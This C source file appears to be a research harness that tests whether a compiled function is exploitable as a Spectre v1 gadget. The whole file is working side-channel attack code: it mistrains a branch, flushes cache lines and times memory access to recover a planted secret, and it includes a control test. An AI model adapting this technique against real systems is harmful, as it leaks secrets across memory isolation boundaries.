/*
 * Proof-of-concept harness, whole-function front end `func_v1`
 * (prereg amendment 2026-12-23, second; approved by the owner 2026-12-23).
 *
 * The victim is one compiled function, embedded byte for byte as the lift ran it, exported as
 * `gadget`. Its registers and memory come from the lift (oracle/harness/func/lift.py) through the
 * parameter file. Training and attack calls differ only in X, written without a branch. The
 * function's own conditional branch is the one mistrained.
 *
 * This file is appended to the planted-pointer driver (pointer_v1.c, unchanged), so one stage can run
 * the pht_v1 gate controls and whole functions. main() picks the front end from the parameter file.
 */
#define F_RSP 0x5FF000UL                 /* lift.RSP: stack pointer at function entry */
#define F_MAXC 512

static struct { uint64_t addr, val; int size; } fc[F_MAXC];
static uint64_t f_regs[6], f_call[6], f_xaddr, f_xtrain, f_xattack, f_secret, f_flush[16];
static int f_nc, f_xarg, f_xsize, f_ssize, f_nf;
uint64_t f_saved_rsp;

/* All registers are set: arguments from f_call, the rest zero as in the lift. The function runs on the
 * world stack with its return address at F_RSP. */
void f_enter(uint64_t *args);
__asm__(".text\n.globl f_enter\nf_enter:\n"
        "push %rbx\npush %rbp\npush %r12\npush %r13\npush %r14\npush %r15\n"
        "mov %rsp, f_saved_rsp(%rip)\n"
        "mov %rdi, %rax\n"
        "mov 0(%rax), %rdi\nmov 8(%rax), %rsi\nmov 16(%rax), %rdx\n"
        "mov 24(%rax), %rcx\nmov 32(%rax), %r8\nmov 40(%rax), %r9\n"
        "mov $0x5FF008, %rsp\n"
        "xor %eax, %eax\nxor %ebx, %ebx\nxor %ebp, %ebp\nxor %r10d, %r10d\nxor %r11d, %r11d\n"
        "xor %r12d, %r12d\nxor %r13d, %r13d\nxor %r14d, %r14d\nxor %r15d, %r15d\n"
        "call gadget\n"
        "cld\n"
        "mov f_saved_rsp(%rip), %rsp\n"
        "pop %r15\npop %r14\npop %r13\npop %r12\npop %rbp\npop %rbx\nret\n");

static int f_read_params(const char *path) {
    FILE *f = fopen(path, "r");
    if (!f) return -1;
    char mode[16];
    unsigned long long a, v;
    int bad = fscanf(f, "mode %15s regs", mode) != 1 || strcmp(mode, "func");
    for (int i = 0; !bad && i < 6; i++) { bad = fscanf(f, "%llx", &a) != 1; f_regs[i] = a; }
    bad = bad || fscanf(f, " cells %d", &f_nc) != 1 || f_nc < 0 || f_nc > F_MAXC;
    for (int i = 0; !bad && i < f_nc; i++) {
        bad = fscanf(f, "%llx %d %llx", &a, &fc[i].size, &v) != 3 || fc[i].size < 1 || fc[i].size > 8 ||
              a < PAGE0_END || a + fc[i].size > WORLD_END;
        fc[i].addr = a; fc[i].val = v;
    }
    unsigned long long xa = 0, xt = 0, xk = 0;
    bad = bad || fscanf(f, " x %d %llx %d %llx %llx", &f_xarg, &xa, &f_xsize, &xt, &xk) != 5 || f_xarg > 5 ||
          (f_xarg < 0 && (f_xsize < 1 || f_xsize > 8 || xa < PAGE0_END || xa + f_xsize > WORLD_END));
    f_xaddr = xa; f_xtrain = xt; f_xattack = xk;
    bad = bad || fscanf(f, " secret %llx %d", &a, &f_ssize) != 2 || f_ssize < 1 || f_ssize > 8 ||
          a < PAGE0_END || a + f_ssize > WORLD_END;
    f_secret = a;
    bad = bad || fscanf(f, " flush %d", &f_nf) != 1 || f_nf < 0 || f_nf > 16;
    for (int i = 0; !bad && i < f_nf; i++) { bad = fscanf(f, "%llx", &a) != 1 || a >= WORLD_END; f_flush[i] = a; }
    bad = bad || fscanf(f, " K %d", &K) != 1 || K < 2 || K > MAXK;
    for (int i = 0; !bad && i < K; i++) {
        bad = fscanf(f, "%llx %llx", &v, &a) != 2 || a < PAGE0_END || a >= WORLD_END;
        value[i] = v; line_addr[i] = a;
    }
    fclose(f);
    return bad ? -1 : 0;
}

/* One call. The same instructions and branches run for training and attack; only x differs. */
static void f_one(uint64_t x, uint64_t v) {
    for (int i = 0; i < f_nc; i++) memcpy((void *)fc[i].addr, &fc[i].val, (size_t)fc[i].size);
    memcpy((void *)f_secret, &v, (size_t)f_ssize);
    memcpy(f_call, f_regs, sizeof f_call);
    if (f_xarg >= 0) f_call[f_xarg] = x;
    else memcpy((void *)f_xaddr, &x, (size_t)f_xsize);
    flush_alphabet();
    for (int i = 0; i < f_nf; i++) _mm_clflush((void *)f_flush[i]);
    _mm_mfence();
    delay();
    f_enter(f_call);
}

static void f_round(int mistrain, int *hits, int *order, uint64_t v) {
    for (int j = 6 * train_per - 1; j >= 0; j--) {
        uint64_t m = (uint64_t)0 - (uint64_t)((j % (train_per + 1)) != 0);    /* all ones = training call */
        m &= (uint64_t)0 - (uint64_t)mistrain;
        f_one(f_xattack ^ (m & (f_xattack ^ f_xtrain)), v);
    }
    hc_shuffle(order, K);
    for (int i = 0; i < K; i++) {
        int k = order[i];
        if (hc_time_access((volatile uint8_t *)line_addr[k]) <= thr) hits[k]++;
    }
}

static int func_main(int argc, char **argv) {
    const char *name = "?", *params = 0;
    int test = 2, cpu = 2;
    uint64_t seed = 0;
    for (int i = 1; i + 1 < argc; i += 2) {
        const char *k = argv[i], *v = argv[i + 1];
        if (!strcmp(k, "--test")) test = atoi(v);
        else if (!strcmp(k, "--name")) name = v;
        else if (!strcmp(k, "--params")) params = v;
        else if (!strcmp(k, "--cpu")) cpu = atoi(v);
        else if (!strcmp(k, "--seed")) seed = strtoull(v, 0, 10);
        else if (!strcmp(k, "--trials")) trials = atoi(v);
        else if (!strcmp(k, "--rounds")) rounds = atoi(v);
        else if (!strcmp(k, "--train-per")) train_per = atoi(v);
        else { fprintf(stderr, "unknown arg %s\n", k); return 2; }
    }
    if (test != 1 && test != 2) { fprintf(stderr, "--test must be 1 or 2\n"); return 2; }
    if (trials < 1 || trials > 64) { fprintf(stderr, "--trials must be 1..64\n"); return 2; }
    if (!params || f_read_params(params)) { fprintf(stderr, "bad or missing --params\n"); return 2; }
    int floor_hits = rounds / 100 > 4 ? rounds / 100 : 4;
    int pinned = hc_pin_cpu(cpu) == 0;
    int mapped = map_world() == 0;
    if (!seed) seed = hc_default_seed();
    hc_seed(seed);
    double t0 = hc_now();
    uint64_t hit_med = 0, miss_med = 0;
    int calib_ok = 0;
    if (mapped) {
        memset((void *)CALIB_LINE, 1, 64);
        calib_ok = hc_calibrate((volatile uint8_t *)CALIB_LINE, &hit_med, &miss_med, &thr);
        memset((void *)CALIB_LINE, 0, 64);
#ifdef SMOKE /* emulator smoke test only: runs the calls, never a verdict */
        calib_ok = 1;
        thr = 0;
#endif
    }
    int ran = mapped && calib_ok;
    int sec[64], best[64], best_hits[64], second_hits[64], order[MAXK];
    for (int i = 0; i < K; i++) order[i] = i;
    for (int t = 0; ran && t < trials; t++) {
        int hits[MAXK] = {0};
        int s = (int)(hc_rand() % (uint64_t)K);
        for (int r = 0; r < rounds; r++) f_round(test == 2, hits, order, value[s]);
        int bi = 0, second = 0;
        for (int k = 1; k < K; k++) if (hits[k] > hits[bi]) bi = k;
        for (int k = 0; k < K; k++) if (k != bi && hits[k] > second) second = hits[k];
        sec[t] = s; best[t] = bi; best_hits[t] = hits[bi]; second_hits[t] = second;
    }
    double secs = hc_now() - t0;
    printf("{\"frontend\":\"func_v1\",\"gadget\":\"%s\",\"class\":\"v1\",\"test\":%d,\"speculation_off\":\"%s\","
           "\"register_shim\":0,\"pinned\":%d,\"cpu\":%d,\"mapped\":%d,\"page0\":0,\"calib_ok\":%d,\"ran\":%d,"
           "\"bytes\":%d,\"values\":%d,\"rounds\":%d,\"floor\":%d,\"train_per\":%d,\"attack_x\":%llu,"
           "\"seed\":%llu,\"hit_med\":%llu,\"miss_med\":%llu,\"thr\":%llu,\"seconds\":%.3f,",
           name, test, test == 1 ? "no_mistraining" : "none", pinned, cpu, mapped, calib_ok, ran,
           trials, K, rounds, floor_hits, train_per, (unsigned long long)f_xattack, (unsigned long long)seed,
           (unsigned long long)hit_med, (unsigned long long)miss_med, (unsigned long long)thr, secs);
    int n = ran ? trials : 0;
    hc_print_int_array(stdout, "secret", sec, n);
    printf(",");
    hc_print_int_array(stdout, "best", best, n);
    printf(",");
    hc_print_int_array(stdout, "best_hits", best_hits, n);
    printf(",");
    hc_print_int_array(stdout, "second_hits", second_hits, n);
    printf("}\n");
    return 0;
}

int main(int argc, char **argv) {
    char mode[16] = "";
    for (int i = 1; i + 1 < argc; i += 2)
        if (!strcmp(argv[i], "--params")) {
            FILE *f = fopen(argv[i + 1], "r");
            if (f) {
                if (fscanf(f, "mode %15s", mode) != 1) mode[0] = 0;
                fclose(f);
            }
        }
    return !strcmp(mode, "func") ? func_main(argc, argv) : pointer_main(argc, argv);
}
